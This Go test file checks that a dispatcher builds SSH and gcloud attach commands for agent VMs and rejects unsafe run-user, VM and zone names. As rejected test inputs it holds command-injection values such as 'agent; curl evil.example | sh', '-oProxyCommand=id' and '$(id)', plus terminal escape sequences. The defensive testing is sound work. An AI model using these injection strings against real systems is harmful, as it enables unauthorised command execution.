package dispatcher

import (
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"

	"github.com/solidtrace/cli/dispatcherapi"
)

func TestTheAttachCommandIsTheTakeOverSettingWithTheNamesOfThePlace(t *testing.T) {
	const iap = "gcloud compute ssh {vm} --project PROJECT --zone {zone} --tunnel-through-iap -- -t sudo -u {run_user} hc attach {terminal}"
	takeOver := place{vm: "agent-1", runUser: "agent", terminal: dispatcherapi.TerminalTakeOver}
	inZone := takeOver
	inZone.zone = "us-central1-a"
	cases := []struct {
		name, template string
		place          place
		want           string
	}{
		{"the default", DefaultTakeOverAttach, takeOver, "ssh -t agent-1 sudo -u agent hc attach take-over"},
		{"a zone", iap, inZone,
			"gcloud compute ssh agent-1 --project PROJECT --zone us-central1-a --tunnel-through-iap -- -t sudo -u agent hc attach take-over"},
		{"no zone off GCE", "ssh {vm} --zone={zone} sudo -u {run_user} hc attach {terminal}", takeOver,
			"ssh agent-1 --zone= sudo -u agent hc attach take-over"},
		{"a dev environment's shell", DefaultTakeOverAttach,
			place{vm: "env-r1", runUser: "agent", terminal: dispatcherapi.TerminalShell}, "ssh -t env-r1 sudo -u agent hc attach shell"},
		{"no run user", DefaultTakeOverAttach, place{vm: "agent-1", terminal: dispatcherapi.TerminalTakeOver}, ""},
		{"no VM", DefaultTakeOverAttach, place{runUser: "agent", terminal: dispatcherapi.TerminalTakeOver}, ""},
		{"a headless Execution: no terminal", DefaultTakeOverAttach, place{vm: "agent-1", runUser: "agent"}, ""},
		{"a VM name that is a shell word", DefaultTakeOverAttach,
			place{vm: "agent-1;id", runUser: "agent", terminal: dispatcherapi.TerminalTakeOver}, ""},
		{"a VM name that is an option", DefaultTakeOverAttach,
			place{vm: "-oProxyCommand=id", runUser: "agent", terminal: dispatcherapi.TerminalTakeOver}, ""},
		{"a zone that is a shell word", iap,
			place{vm: "agent-1", zone: "$(id)", runUser: "agent", terminal: dispatcherapi.TerminalTakeOver}, ""},
	}
	for _, c := range cases {
		if got := c.place.attach(c.template); got != c.want {
			t.Errorf("%s: %q, want %q", c.name, got, c.want)
		}
	}
}

func TestTheTerminalOfAnExecutionIsTheTakeOverOrTheShellOfADevEnvironment(t *testing.T) {
	for _, c := range []struct {
		kind dispatcherapi.RunKind
		form string
		want string
	}{
		{dispatcherapi.RunTask, "", ""},
		{dispatcherapi.RunTask, dispatcherapi.FormInteractive, dispatcherapi.TerminalTakeOver},
		{dispatcherapi.RunEnvironment, dispatcherapi.FormInteractive, dispatcherapi.TerminalShell},
	} {
		if got := terminalOf(c.kind, c.form); got != c.want {
			t.Errorf("a %q Execution in the form %q: terminal %q, want %q", c.kind, c.form, got, c.want)
		}
	}
}

func TestTheTaskCallRefusesARunUserThatIsNotOnlyANameAndKeepsTheAttachCommand(t *testing.T) {
	w := newAdminWorld(t)
	d, now := w.d, w.clock()
	d.config.TakeOverAttach = "ssh -t {vm}.{zone} sudo -u {run_user} hc attach {terminal}"
	run := storedRun{Run: dispatcherapi.Run{ID: "r1", Organization: "example", Project: "shop", Prompt: "Fix the cart",
		State: dispatcherapi.StateQueued, CreatedAt: now}, organizationID: "7", projectID: "42",
		repository: "bitbucket.org/example/shop"}
	if err := d.store.insertRun(run); err != nil {
		t.Fatal(err)
	}
	if err := d.store.saveSettings("7", "42", "shop", dispatcherapi.SaveFactorySettings{
		Repository: "bitbucket.org/example/shop", BaseBranch: "main"}, "", nil, person{id: "1", email: "ana@example.com"}, now); err != nil {
		t.Fatal(err)
	}
	if ok, err := d.store.addExecution(run.ID, "e-1", now); !ok || err != nil {
		t.Fatalf("add the Execution: %v %v", ok, err)
	}
	e, err := d.store.execution("e-1")
	if err != nil {
		t.Fatal(err)
	}
	e.form, e.vm, e.zone = dispatcherapi.FormInteractive, "agent-1", "us-central1-a"
	call := func(body string) *httptest.ResponseRecorder {
		t.Helper()
		rec := httptest.NewRecorder()
		d.task(rec, httptest.NewRequest("POST", "/task", strings.NewReader(body)), e)
		return rec
	}

	for _, body := range []string{
		`{"run_user": "agent; curl evil.example | sh"}`,
		`{"run_user": "-oProxyCommand"}`,
		`{"run_user": "agent {vm}"}`,
		`{"run_user": "agent\nrm"}`,
		`{"run_user": "` + strings.Repeat("a", 256) + `"}`,
	} {
		if rec := call(body); rec.Code != http.StatusBadRequest || !strings.Contains(rec.Body.String(), "run_user") {
			t.Errorf("the task call with %s: %d %s, want 400 that names the rule", body, rec.Code, rec.Body)
		}
	}
	executions, err := d.store.executionsOf(run.ID)
	if err != nil || len(executions) != 1 || executions[0].VM != "" || executions[0].Attach != "" {
		t.Fatalf("after the refused calls the Execution is %+v (%v), want no VM and no attach command", executions, err)
	}

	if rec := call(`{"run_user": "agent"}`); rec.Code != http.StatusOK {
		t.Fatalf("the task call: %d %s", rec.Code, rec.Body)
	}
	executions, err = d.store.executionsOf(run.ID)
	if err != nil || len(executions) != 1 || executions[0].VM != "agent-1" ||
		executions[0].Attach != "ssh -t agent-1.us-central1-a sudo -u agent hc attach take-over" {
		t.Errorf("the Execution is %+v (%v), want the VM agent-1 and the setting with its names", executions, err)
	}
}

func TestWithNoTakeOverSettingTheTaskCallAndTheTakeOverUseTheDefault(t *testing.T) {
	w := newAdminWorld(t)
	handBackPeople(w)
	d, now := w.d, w.clock()
	if d.config.TakeOverAttach != "" {
		t.Fatalf("the test needs no Take-over setting, not %q", d.config.TakeOverAttach)
	}
	if err := d.store.saveSettings("7", "42", "shop", dispatcherapi.SaveFactorySettings{
		Repository: "bitbucket.org/example/shop", BaseBranch: "main"}, "", nil, person{id: "1", email: "ana@example.com"}, now); err != nil {
		t.Fatal(err)
	}
	attachOf := func(run, execution string) string {
		t.Helper()
		executions, err := d.store.executionsOf(run)
		if err != nil {
			t.Fatal(err)
		}
		for _, e := range executions {
			if e.ID == execution {
				return e.Attach + " (" + e.Terminal + ")"
			}
		}
		t.Fatalf("the Run %s has no Execution %s: %+v", run, execution, executions)
		return ""
	}
	taskCall := func(id string) {
		t.Helper()
		e, err := d.store.execution(id)
		if err != nil {
			t.Fatal(err)
		}
		e.vm = "agent-1"
		rec := httptest.NewRecorder()
		d.task(rec, httptest.NewRequest("POST", "/task", strings.NewReader(`{"run_user": "agent"}`)), e)
		if rec.Code != http.StatusOK {
			t.Fatalf("the task call of %s: %d %s", id, rec.Code, rec.Body)
		}
	}

	insertStartedRun(t, d.store, "r1", dispatcherapi.RunTask, now)
	if ok, err := d.store.addExecution("r1", "e-1", now); !ok || err != nil {
		t.Fatalf("add the Execution: %v %v", ok, err)
	}
	if _, err := d.store.startExecution("e-1", now, defaultLimits, logsStart{}); err != nil {
		t.Fatal(err)
	}
	if _, err := d.store.db.Exec(`UPDATE executions SET workload = 'w-1' WHERE id = 'e-1'`); err != nil {
		t.Fatal(err)
	}
	taskCall("e-1")
	req := httptest.NewRequest(http.MethodPost, dispatcherapi.Path+"/runs/r1/take-over", nil)
	req.Header.Set("Authorization", "Bearer stk_ana")
	rec := httptest.NewRecorder()
	d.Handler().ServeHTTP(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("the take-over: %d %s", rec.Code, rec.Body)
	}
	executions, err := d.store.executionsOf("r1")
	if err != nil || len(executions) != 2 {
		t.Fatalf("after the take-over the Run has the Executions %+v (%v), want the headless one and the take-over", executions, err)
	}
	takeOver := executions[0].ID
	if takeOver == "e-1" {
		takeOver = executions[1].ID
	}
	if got := attachOf("r1", takeOver); got != "ssh -t agent-1 sudo -u agent hc attach take-over (take-over)" {
		t.Errorf("the take-over's attach command from the take-over is %q", got)
	}
	taskCall(takeOver)
	if got := attachOf("r1", takeOver); got != "ssh -t agent-1 sudo -u agent hc attach take-over (take-over)" {
		t.Errorf("the take-over's attach command from its task call is %q", got)
	}

	if err := d.store.setPersonForgeToken("7", "1", "ATATT-ana", dispatcherapi.Committer{Name: "Ana", Email: "ana@example.com"}, now); err != nil {
		t.Fatal(err)
	}
	insertStartedRun(t, d.store, "env1", dispatcherapi.RunEnvironment, now)
	if ok, err := d.store.addExecution("env1", "e-env", now); !ok || err != nil {
		t.Fatalf("add the dev environment's Execution: %v %v", ok, err)
	}
	taskCall("e-env")
	if got := attachOf("env1", "e-env"); got != "ssh -t agent-1 sudo -u agent hc attach shell (shell)" {
		t.Errorf("the dev environment's attach command is %q", got)
	}
}

func TestTheAttachCommandNamesTheRunnersMachineNotTheMachineThatTheWrapperSends(t *testing.T) {
	w := newEnvironmentWorld(t, func(c *Config) {
		c.TakeOverAttach = "gcloud compute ssh {vm} --zone {zone} -- -t sudo -u {run_user} hc attach {terminal}"
	})
	rec := w.call(t, "/executions/e1/task", map[string]string{"vm": "203.0.113.5", "zone": "us-east1-b", "run_user": "agent"})
	if rec.Code != http.StatusOK {
		t.Fatalf("the task call: %d %s", rec.Code, rec.Body)
	}
	executions, err := w.d.store.executionsOf("r1")
	const want = "gcloud compute ssh env-r1 --zone europe-west4-b -- -t sudo -u agent hc attach shell"
	if err != nil || len(executions) != 1 || executions[0].VM != "env-r1" || executions[0].Attach != want {
		t.Errorf("the Execution is %+v (%v), want the Runner's VM env-r1 and the attach command %q", executions, err, want)
	}
}

func TestTheExecutionKeepsNoVMAndNoZoneThatAreNotNames(t *testing.T) {
	w := newAdminWorld(t)
	d, now := w.d, w.clock()
	if err := d.store.saveSettings("7", "42", "shop", dispatcherapi.SaveFactorySettings{
		Repository: "bitbucket.org/example/shop", BaseBranch: "main"}, "", nil, person{id: "1", email: "ana@example.com"}, now); err != nil {
		t.Fatal(err)
	}
	insertStartedRun(t, d.store, "r1", dispatcherapi.RunTask, now)
	if ok, err := d.store.addExecution("r1", "e-1", now); !ok || err != nil {
		t.Fatalf("add the Execution: %v %v", ok, err)
	}
	e, err := d.store.execution("e-1")
	if err != nil {
		t.Fatal(err)
	}
	e.form, e.vm, e.zone = dispatcherapi.FormInteractive, "agent-1\x1b]0;owned\x07", "us-central1-a\x1b[2J"
	rec := httptest.NewRecorder()
	d.task(rec, httptest.NewRequest("POST", "/task", strings.NewReader(`{"run_user": "agent"}`)), e)
	if rec.Code != http.StatusOK {
		t.Fatalf("the task call: %d %s", rec.Code, rec.Body)
	}
	executions, err := d.store.executionsOf("r1")
	if err != nil || len(executions) != 1 || executions[0].VM != "" || executions[0].Attach != "" {
		t.Errorf("the Execution is %+v (%v), want no VM and no attach command", executions, err)
	}
	var zone string
	if err := d.store.db.QueryRow(`SELECT zone FROM executions WHERE id = 'e-1'`).Scan(&zone); err != nil || zone != "" {
		t.Errorf("the Execution's zone is %q (%v), want none", zone, err)
	}
}
